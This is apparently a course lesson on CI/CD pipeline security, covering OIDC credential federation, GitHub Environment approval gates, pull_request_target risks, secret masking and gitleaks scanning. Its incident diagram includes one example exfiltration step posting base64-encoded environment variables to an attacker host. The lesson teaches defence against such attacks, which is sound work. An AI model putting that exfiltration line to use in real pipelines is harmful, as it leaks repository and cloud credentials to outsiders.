# 07 - Pipeline Security & Secrets Management

<!-- hero: hld -->
**Track 10: CI/CD & GitOps · Lesson 8 of 9** · Prerequisites: [01 - GitHub Actions Deep Dive](../01-github-actions-deep-dive/README.md), [05 - GitOps & ArgoCD](../05-gitops-and-argocd/README.md)

> [!sixty]
> 1. **Eliminate static cloud credentials with OIDC.** Runners mint short-lived JWTs (`id-token: write`) and exchange them with AWS, Azure, GCP, or Vault for 15-minute scoped session tokens.
> 2. **Bind OIDC trust policies to protected GitHub Environments.** Requiring `sub: repo:org/repo:environment:production` ensures cloud tokens cannot be minted until human reviewers approve the Environment gate.
> 3. **Never check out untrusted PR code inside `pull_request_target`.** Unlike `pull_request`, `pull_request_target` runs in the base repo's privileged context with secrets and a read/write `GITHUB_TOKEN`.
> 4. **Mask dynamically fetched runtime secrets with `::add-mask::`.** GitHub automatically redacts `secrets.*`, but secrets pulled at runtime from Vault or Secrets Manager print in cleartext unless masked explicitly.
> 5. **Enforce pre-commit and CI secret scanning with `gitleaks`.** Catching leaked keys before push prevents permanent exposure in Git history.

> [!TIP]
> **The Golden Rule of Pipeline Security**: **Zero standing credentials in CI runners.** Never store static cloud passwords, API tokens, or service principal client secrets in GitHub repository secrets. Authenticate exclusively via **OpenID Connect (OIDC) Workload Identity Federation**. Scope federated trust policies strictly to specific environments (`repo:org/repo:environment:production`), and never check out untrusted pull request code in workflows triggered by `pull_request_target`.

## Roadmap

CI/CD runners hold the keys to your container registries and production clusters. Hardening them requires replacing static secrets with OIDC workload identity, locking down PR triggers, and gating production with protected Environments.

After this lecture you will be able to:
- Design passwordless OIDC trust policies across Azure Entra ID (`api://AzureADTokenExchange`), AWS IAM (`sts.amazonaws.com`), GCP, and HashiCorp Vault.
- Enforce GitHub Environment protection rules so human approval gates precede OIDC token minting.
- Explain why checking out fork PR code under `pull_request_target` leads to full secret exfiltration.
- Redact dynamic runtime secrets with `::add-mask::` and scan repositories with `gitleaks`.

> [!key]
> Replace static CI secrets with OIDC trust policies bound to protected GitHub Environments, never run untrusted fork code under `pull_request_target`, and mask dynamic secrets with `::add-mask::`.

<!-- play: learn-cicd-canary-lab -->

---

## 1. Visual Mental Models: Static Credentials vs OIDC Identity Federation

A CI/CD pipeline possesses elevated administrative privileges: it compiles arbitrary code, pushes container images, and promotes changes to live clusters. If a runner credential leaks, attackers gain lateral access to your production cloud environment.

### Static Secrets vs OpenID Connect (OIDC) Federation

**Part 1: Path A — Flawed Legacy Architecture (Static Credentials)**

```mermaid
sequenceDiagram
    autonumber
    actor Runner1 as Actions Runner
    participant Cloud1 as Cloud IAM (AWS/Azure/GCP)

    Runner1->>Cloud1: Auth with static secret (2-year-old GitHub Secret)
    Note over Runner1,Cloud1: Permanent, un-scoped, valid from any IP<br/>If leaked in logs, attacker keeps indefinite access
```

**Part 2: Path B — Modern Zero-Trust Architecture (OIDC Federation)**

```mermaid
sequenceDiagram
    autonumber
    actor Runner2 as Actions Runner
    participant GHOIDC as GitHub OIDC Issuer
    participant Cloud2 as Cloud STS / WIF

    Runner2->>GHOIDC: Request OIDC JWT (id-token: write)
    GHOIDC-->>Runner2: Signed JWT [repo, branch, env]
    Runner2->>Cloud2: Present JWT to Cloud STS
    Note over Cloud2: Verifies signature & sub claim:<br/>repo:my-org/api:environment:production
    Cloud2-->>Runner2: Mint 15-min ephemeral session token
    Note over Runner2: Zero secrets stored - expires in 15m
```

---

### The Pull Request Security Boundary: `pull_request` vs `pull_request_target`

**Part 1: `on: pull_request` (Safe Default)**

```mermaid
flowchart TD
    PRRun["Runs in context of FORK / PR Branch"]
    PRSec["Secrets: WITHHELD by default"]
    PRPerm["GITHUB_TOKEN: Read-Only"]
    PRRun --- PRSec
    PRRun --- PRPerm
```

**Part 2: `on: pull_request_target` (High Risk!)**

```mermaid
flowchart TD
    PRTRun["Runs in context of BASE REPO (main)"]
    PRTSec["Secrets: ACCESSIBLE"]
    PRTPerm["GITHUB_TOKEN: Read/Write"]
    Exploit["CRITICAL EXPLOIT: Checkout of PR head.sha<br/>+ npm/make script STEALS all repo secrets"]
    PRTRun --- PRTSec --- PRTPerm --- Exploit
```

---

## 2. Technical Comparison: OIDC Trust Policies Across Clouds

### Cloud OIDC Workload Identity Specification Matrix

| Cloud Provider | Identity Mechanism | Audience Claim (`aud`) | Subject Claim (`sub`) Pattern |
| :--- | :--- | :--- | :--- |
| **Azure (Entra ID)** | Federated Identity Credential | `api://AzureADTokenExchange` | `repo:<org>/<repo>:environment:<env-name>` |
| **AWS (IAM STS)** | AssumeRoleWithWebIdentity | `sts.amazonaws.com` | `repo:<org>/<repo>:environment:<env-name>` |
| **Google Cloud (GCP)**| Workload Identity Federation | Default GCP STS URL | `assertion.repository == '<org>/<repo>'` |
| **HashiCorp Vault** | Vault JWT/OIDC Auth Method | Configured Vault Role | `repo:<org>/<repo>:ref:refs/heads/main` |

---

### Least-Privilege Environment Protection Topology

By tying OIDC trust claims to a GitHub **Environment** rather than a generic branch, cloud credentials cannot be minted unless human approval gates pass:

```
┌────────────────────────────────┐
│ Pull Request Merged to 'main'   │
└────────────────────────────────┘
                │
                ▼
┌────────────────────────────────┐
│ GitHub Actions Runner VM       │
│ Job: deploy-production         │
│ environment: production        │
└────────────────────────────────┘
                │
                ▼
┌────────────────────────────────┐
│ GitHub Environment Gate        │ ◄─── PagerDuty / Slack Alert: "Approve deploy to Production?"
│ Required Reviewers: 2 SRE Leads│
└────────────────────────────────┘
                │
                │ [Approved by Human]
                ▼
┌────────────────────────────────┐
│ GitHub OIDC Token Service      │
│ Mints JWT with claim:          │
│ sub: repo:org/api:env:prod     │
└────────────────────────────────┘
                │
                ▼
┌────────────────────────────────┐
│ Cloud Provider (Azure / AWS)   │
│ Validates 'env:prod' claim     │
│ Issues 15-Minute IAM Token     │
└────────────────────────────────┘
```

> [!model]
> Think of **OIDC Workload Identity Federation** like a **single-use hotel keycard issued at check-in** instead of a master brass key taped under the mat: the cloud STS inspects your signed GitHub passport (`repo`, `environment`), issues a 15-minute keycard, and revokes it automatically when the job finishes.

---

## 3. Production War Story: The `pull_request_target` Zero-Day Exfiltration

### Incident Overview
A prominent open-source enterprise container management repository integrated automated PR labeling and benchmarking. The workflow used `on: pull_request_target` to allow bot comments on fork PRs. 

An anonymous external contributor submitted a pull request that subtly modified `package.json` and a benchmark runner script. Because the workflow checked out the PR head commit and ran `npm run bench` inside the `pull_request_target` context, the attacker's script executed with full access to repository secrets, exfiltrating the project's production PyPI, Docker Hub, and AWS administrative credentials.

> [!pitfall]
> **Checking out `github.event.pull_request.head.sha` inside `on: pull_request_target`, or omitting `environment: production` on deploy jobs.** The first lets untrusted fork PRs execute arbitrary scripts with repository secrets; the second bypasses human approval gates and breaks environment-scoped OIDC claims.

### The Catastrophic Failure Sequence

**Part 1: Privileged Checkout of Untrusted Fork Code**

```mermaid
sequenceDiagram
    autonumber
    actor Attacker as Fork Contributor
    participant GH as GitHub Actions
    participant Runner as Runner (Base Context)

    Attacker->>GH: Open Fork PR altering test script to curl env
    Note over GH: Triggers on: pull_request_target<br/>Unlocks base repo write secrets
    GH->>Runner: Provision Runner with base secrets
    Note over Runner: actions/checkout ref: head.sha<br/>Checks out untrusted code into privileged VM
```

**Part 2: Secret Exfiltration & Account Compromise**

```mermaid
sequenceDiagram
    autonumber
    participant Runner as Runner (Base Context)
    participant HackerServer as Attacker C2 Server
    actor Attacker as Fork Contributor

    Note over Runner: Runs npm run test / benchmark
    Runner->>HackerServer: POST https://attacker.io/leak $(printenv | base64)
    HackerServer-->>Attacker: Captures AWS & Docker Hub tokens
    Note over Attacker: Initiates extortion / cryptomining
```

### Root Cause Analysis
1. **Misunderstanding `pull_request_target`**: The developers believed `pull_request_target` was merely a convenience trigger for labels. They did not realize it executes in the context of the **base repository**, unlocking write permissions and secret access.
2. **Checking Out Untrusted Fork Code**: The workflow explicitly instructed `actions/checkout` to pull the untrusted branch commit (`${{ github.event.pull_request.head.sha }}`) and then executed untrusted scripts (`npm install`, `npm test`).
3. **Absence of Secret Scanners**: The pipeline lacked local scanning tools to detect exfiltration commands.

### The Remediation & Permanent Hardening Rules
1. **Never Check Out Untrusted Code in `pull_request_target`**: If using `pull_request_target`, only use it for non-executable actions (like adding labels or checking PR title format). Never run `actions/checkout` with untrusted ref parameters!
2. **Use Standard `pull_request` for Testing**: Test execution must always run under `on: pull_request`, where secrets are strictly withheld from fork PRs.
3. **Pre-Commit Secret Scanning**: Integrate `gitleaks` into pre-commit and CI to prevent credential leakage.

---

## 4. Multi-Cloud Production OIDC Pipeline Implementations

Below are battle-tested, zero-standing-credential deployment workflows for **Azure**, **AWS**, and **Google Cloud (GCP)** using OpenID Connect federation.

### Azure OIDC Production Pipeline (`.github/workflows/deploy-azure.yml`)

```yaml
name: Deploy to Azure AKS via OIDC

on:
  push:
    branches: [main]

permissions: {}

jobs:
  deploy:
    name: Deploy to Production
    runs-on: ubuntu-latest
    environment: production # Gates execution with required reviewers!
    permissions:
      contents: read
      id-token: write # MANDATORY: Enables GitHub OIDC token minting!
    steps:
      - name: Checkout Code
        uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11 # v4.1.1

      - name: Authenticate to Azure via OIDC
        uses: azure/login@cb79c3a13d1bd164b6426355ff30e16d2964e488 # v1.6.1
        with:
          client-id: ${{ vars.AZURE_CLIENT_ID }}         # Application (Client) ID
          tenant-id: ${{ vars.AZURE_TENANT_ID }}         # Directory (Tenant) ID
          subscription-id: ${{ vars.AZURE_SUBSCRIPTION_ID }}

      - name: Get AKS Cluster Credentials
        uses: azure/aks-set-context@4e5561428127040151d69224c3943360a761433e # v3.2
        with:
          resource-group: ${{ vars.AZURE_RESOURCE_GROUP }}
          cluster-name: ${{ vars.AZURE_CLUSTER_NAME }}

      - name: Deploy to Kubernetes
        run: |
          kubectl rollout status deployment/order-api -n production --timeout=3m
```

---

### AWS OIDC Production Pipeline (`.github/workflows/deploy-aws.yml`)

```yaml
name: Deploy to AWS EKS via OIDC

on:
  push:
    branches: [main]

permissions: {}

jobs:
  deploy:
    name: Deploy to Production EKS
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write # Required for AWS STS AssumeRoleWithWebIdentity
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11

      - name: Configure AWS Credentials via OIDC
        uses: aws-actions/configure-aws-credentials@010d0da01d0b5a38af31e9c3470dbfdabdecca3a # v4.0.1
        with:
          role-to-assume: arn:aws:iam::123456789012:role/GitHubActionsProductionDeployer
          aws-region: us-east-1
          audience: sts.amazonaws.com

      - name: Update Kubeconfig
        run: |
          aws eks update-kubeconfig --name production-eks-cluster --region us-east-1

      - name: Apply Manifests
        run: |
          kubectl apply -f k8s/production/
```

---

### Google Cloud (GCP) OIDC Production Pipeline (`.github/workflows/deploy-gcp.yml`)

```yaml
name: Deploy to GCP GKE via Workload Identity

on:
  push:
    branches: [main]

permissions: {}

jobs:
  deploy:
    name: Deploy to Production GKE
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write # Required for GCP STS exchange
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11

      - name: Authenticate to Google Cloud via Workload Identity
        uses: google-github-actions/auth@55bd3a7c3372186bba270a4418f817b44a299d29 # v2.0.0
        with:
          workload_identity_provider: 'projects/123456789/locations/global/workloadIdentityPools/github-pool/providers/github-provider'
          service_account: 'gke-deployer@my-project.iam.gserviceaccount.com'

      - name: Get GKE Cluster Credentials
        uses: google-github-actions/get-gke-credentials@660166042a3f7ffec8c8ea9387498cbe11311545 # v2.0.0
        with:
          cluster_name: 'prod-gke-cluster'
          location: 'us-central1-a'

      - name: Deploy
        run: |
          kubectl apply -k overlays/production
```

---

## 5. Practical Hands-On Verification Laboratory

In this laboratory, you will configure a protected GitHub Environment using the GitHub CLI, enforce required reviewers and wait timers, and verify automated pre-commit secret scanning with Gitleaks.

### Step 1: Configure Protected Production Environment via `gh` CLI

Create and configure a production environment that requires human review:

```bash
# 1. Create the environment
gh api -X PUT repos/:owner/:repo/environments/production

# 2. Add required reviewer (Replace with your GitHub username)
MY_USER_ID=$(gh api user -q .id)
gh api -X PUT repos/:owner/:repo/environments/production \
  -H "Accept: application/vnd.github+json" \
  -F "reviewers[][type]=User" \
  -F "reviewers[][id]=$MY_USER_ID" \
  -F "wait_timer=5"
```

*Expected API Response:*
```json
{
  "name": "production",
  "protection_rules": [
    {
      "type": "required_reviewers",
      "reviewers": [{ "reviewer": { "id": 1234567 } }]
    },
    {
      "type": "wait_timer",
      "wait_timer": 5
    }
  ]
}
```

---

### Step 2: Establish Pre-Commit Gitleaks Secret Scanning

Install and execute Gitleaks to detect leaked tokens in local Git history:

```bash
# Run standalone Gitleaks detection
gitleaks detect --verbose --redact
```

*Expected Output when Clean:*
```text
    ○
    │╲
    │ ○
    ○  새
    No leaks found! Enjoy your clean Git history.
```

---

### Step 3: Implement Automated Gitleaks Action in CI

Add `.github/workflows/secret-scan.yml`:

```yaml
name: Secret Leak Detection

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  gitleaks:
    name: Scan for Hardcoded Secrets
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11
        with:
          fetch-depth: 0 # Deep clone required to scan entire git commit log

      - name: Run Gitleaks Scanner
        uses: gitleaks/gitleaks-action@f627705141f21226cf7706d9d0685f0b0942479f # v2.3.4
        env:
          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
```

---

## 6. Command Quick-Reference Cheat Sheet

| Command / Flag | Action / Objective | Example Scenario |
| :--- | :--- | :--- |
| `permissions: id-token: write` | Grant runner permission to request OIDC JWT | Prerequisite for all cloud OIDC federation |
| `gh secret list --env production` | List secrets scoped strictly to production | Audit environment secret boundaries |
| `gitleaks detect -v` | Deep scan local repository for passwords and tokens | Pre-commit validation hook |
| `gh api .../environments/<env>` | Inspect environment protection rules and reviewers | Governance and compliance audits |
| `az ad app federated-credential create` | Link GitHub OIDC subject to Azure Managed Identity | Set up passwordless cloud deployments |

> [!cheatsheet] Pipeline Security & Secrets — Master Cheat Sheet
> ### 1. OIDC & Environment Governance
> - `permissions: { id-token: write }`: Allow runner to mint an OIDC JWT.
> - `environment: production`: Trigger required human reviewers and inject `environment:production` into the JWT `sub` claim.
> - `aud`: `sts.amazonaws.com` (AWS) or `api://AzureADTokenExchange` (Azure Entra ID).
>
> ### 2. Secret Hygiene & Scanning
> - `echo "::add-mask::$TOKEN"`: Redact dynamically fetched runtime secrets from GitHub Actions logs.
> - `gitleaks detect -v`: Scan repository commits for accidentally committed credentials.
> - `gh secret list --env production`: Audit secrets scoped to the production environment.
>
> ### 3. Zero-Trust Pipeline Checklist
> - [ ] Zero static cloud passwords or long-lived IAM keys in repository secrets
> - [ ] OIDC trust policy scoped to `repo:<org>/<repo>:environment:<env>`
> - [ ] `pull_request_target` never checks out or executes untrusted fork PR code
> - [ ] Dynamic secrets fetched from Vault/Secrets Manager are immediately passed to `::add-mask::`

---

## 7. Operational Validation Checkpoints

### Scenario 1: `403 Forbidden: Invalid Identity Token (Audience Mismatch)`
**Context:** When attempting to log in to Azure or AWS via OIDC, the `azure/login` or `aws-actions/configure-aws-credentials` action fails with:
`Error: OpenIDConnect: OpenIDConnect provider's HTTPS response does not match configured audience`

<details>
<summary>View Diagnostic Workflow & Resolution</summary>

**Root Cause:**  
The cloud provider IAM trust policy expects an exact `aud` (Audience) claim. By default, AWS expects `sts.amazonaws.com`, while Azure expects `api://AzureADTokenExchange`. If the action does not specify the matching audience, the cloud STS rejects the handshake.

**Resolution Steps:**
1. In the AWS action, configure `audience: sts.amazonaws.com`.
2. In Azure, verify that the Federated Credential configuration in Entra ID has the audience set to `api://AzureADTokenExchange`.
3. Verify that the job includes `permissions: id-token: write`.
</details>

---

### Scenario 2: Pipeline Secret Stored in Secret Manager Leaks via Test Logs
**Context:** An integration test executes a curl command that outputs HTTP response payloads. A token returned in the payload is printed to stdout and appears in cleartext in GitHub Actions public logs.

<details>
<summary>View Diagnostic Workflow & Resolution</summary>

**Root Cause:**  
GitHub Actions automatically masks secrets declared in `secrets.*`. However, dynamic secrets fetched at runtime (e.g. from HashiCorp Vault or AWS Secrets Manager) are not automatically masked unless explicitly registered with the runner.

**Resolution Steps:**
Use the `::add-mask::` workflow command as soon as the dynamic secret is retrieved:
```bash
TOKEN=$(curl -s https://vault.internal/v1/secret/token)
echo "::add-mask::$TOKEN"
echo "SECRET_TOKEN=$TOKEN" >> $GITHUB_ENV
```
GitHub Actions will redact every occurrence of `$TOKEN` from all subsequent console outputs with `***`.
</details>

---

### Scenario 3: Production Deployment Bypasses Human Review
**Context:** An engineer pushes a commit directly to `main`. The deployment job runs immediately and updates production without waiting for SRE approval.

<details>
<summary>View Diagnostic Workflow & Resolution</summary>

**Root Cause:**  
The job in the workflow YAML omitted the `environment: production` key. Protection rules (required reviewers, timers) are bound strictly to **Environments**, not to job names.

**Resolution Steps:**
Always bind production deployment jobs to the protected environment:
```yaml
jobs:
  deploy-prod:
    runs-on: ubuntu-latest
    environment: production # MANDATORY: Triggers approval gate!
```
</details>

---

## 8. Further Reading & Official Documentation

- [GitHub Actions Documentation: About Security Hardening with OIDC](https://docs.github.com/en/actions/deployment/security-hardening-your-deployments/about-security-hardening-with-openid-connect)
- [Microsoft Entra ID: Workload Identity Federation](https://learn.microsoft.com/en-us/entra/workload-id/workload-identity-federation)
- [AWS IAM: Creating OpenID Connect Identity Providers](https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_providers_create_oidc.html)
- [Google Cloud Workload Identity Federation with GitHub Actions](https://cloud.google.com/iam/docs/workload-identity-federation-with-other-providers)
- [Gitleaks: Standalone Secret Detection for Git](https://github.com/gitleaks/gitleaks)

---

## Interview questions

> [!interview]
> **Why is checking out a pull request head commit inside a `pull_request_target` workflow a critical vulnerability?**  
> Unlike `pull_request` (which withholds secrets and issues a read-only `GITHUB_TOKEN` for forks), `pull_request_target` executes in the privileged context of the base repository with access to secrets and write permissions. Executing untrusted PR code (`npm test`, `make`, build scripts) lets an attacker exfiltrate all workflow secrets.

> [!interview]
> **How do GitHub Environments strengthen OIDC federation beyond branch-based trust policies?**  
> By binding the cloud IAM trust policy to `sub: repo:<org>/<repo>:environment:production` and configuring required reviewers on the `production` Environment in GitHub, the runner cannot even mint a valid production OIDC JWT until human approvers sign off.

> [!interview]
> **If a CI job fetches a temporary secret from HashiCorp Vault at runtime and prints HTTP debug output, why doesn't GitHub Actions automatically mask it?**  
> GitHub Actions only auto-masks values registered in `secrets.*`. Dynamic values retrieved from external secret managers at runtime must be registered via `echo "::add-mask::$VALUE"` so the runner redacts them from all subsequent log lines.

---

## Quiz

Test your understanding with these 6 quick questions, or take the full [16-question Pipeline Security & Secrets Quiz](/practice/quiz/learn-cicd-07-pipeline-security-secrets/).

<details>
<summary><strong>1. What is the main security difference between `on: pull_request` and `on: pull_request_target` for fork PRs?</strong></summary>

`pull_request` withholds secrets and gives a read-only `GITHUB_TOKEN`, whereas `pull_request_target` runs in the base repo's privileged context with secrets and a read/write token.
</details>

<details>
<summary><strong>2. What audience (`aud`) claim does Azure Entra ID expect for GitHub OIDC federated credentials, versus AWS IAM STS?</strong></summary>

Azure Entra ID expects `api://AzureADTokenExchange`, while AWS IAM STS expects `sts.amazonaws.com`.
</details>

<details>
<summary><strong>3. Why did a production deployment run without waiting for SRE approval even though the `production` Environment had required reviewers configured?</strong></summary>

The deploy job in the workflow YAML omitted `environment: production`; GitHub Environment protection rules only fire when the job explicitly binds to that environment.
</details>

<details>
<summary><strong>4. How do you prevent a dynamic secret fetched from Vault from appearing in cleartext in GitHub Actions logs?</strong></summary>

Immediately register it with `echo "::add-mask::$SECRET"` before any command prints or uses it.
</details>

<details>
<summary><strong>5. Which tool scans local repositories and CI diffs for accidentally committed API keys and tokens?</strong></summary>

`gitleaks` (e.g., `gitleaks detect -v`).
</details>

<details>
<summary><strong>6. What `sub` claim pattern locks an AWS or Azure OIDC trust policy to a specific GitHub Environment?</strong></summary>

`repo:<org>/<repo>:environment:<env-name>`
</details>

---

## Summary

- **Zero standing secrets:** Replace static cloud credentials with OIDC Workload Identity Federation (`id-token: write`) minting short-lived tokens.
- **Bind trust to Environments:** Scope cloud `sub` claims to `environment:production` so human approval gates protect token issuance.
- **Guard PR triggers:** Never check out or execute untrusted fork PR code under `pull_request_target`.
- **Mask and scan:** Use `::add-mask::` for dynamic runtime secrets and `gitleaks` to block hardcoded credentials.

---

## Next

Continue to [08 - Capstone Project: End-to-End GitOps CI/CD Platform](../08-capstone-project/README.md) to integrate every discipline from this track into a single enterprise delivery pipeline.
